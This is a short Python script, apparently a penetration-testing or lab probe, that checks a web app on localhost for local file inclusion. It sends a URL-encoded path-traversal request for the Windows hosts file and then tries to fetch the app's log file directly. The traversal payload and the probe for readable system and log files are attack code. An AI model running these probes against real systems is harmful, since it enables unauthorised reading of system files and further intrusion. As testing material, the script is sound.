import requests
from urllib.parse import quote

print('[*] Testing LFI vulnerability...')
session = requests.Session()

# Test LFI with Windows hosts file
test_path = '../../../windows/system32/drivers/etc/hosts'
encoded_path = quote(test_path, safe='')
test_url = f'http://localhost:5000/{encoded_path}'

try:
    response = session.get(test_url)
    print(f'[*] LFI test status: {response.status_code}')
    if response.status_code == 200 and 'localhost' in response.text:
        print('[+] LFI vulnerability confirmed!')
        print(f'[*] Content preview: {response.text[:200]}...')
    else:
        print('[-] LFI not confirmed')
except Exception as e:
    print(f'[-] Error: {e}')

print('[*] Testing log inclusion...')
try:
    response = session.get('http://localhost:5000/app.log')
    print(f'[*] Log direct access status: {response.status_code}')
    if response.status_code == 200:
        print(f'[+] Log accessible! Preview: {response.text[:200]}...')
except Exception as e:
    print(f'[-] Error: {e}')
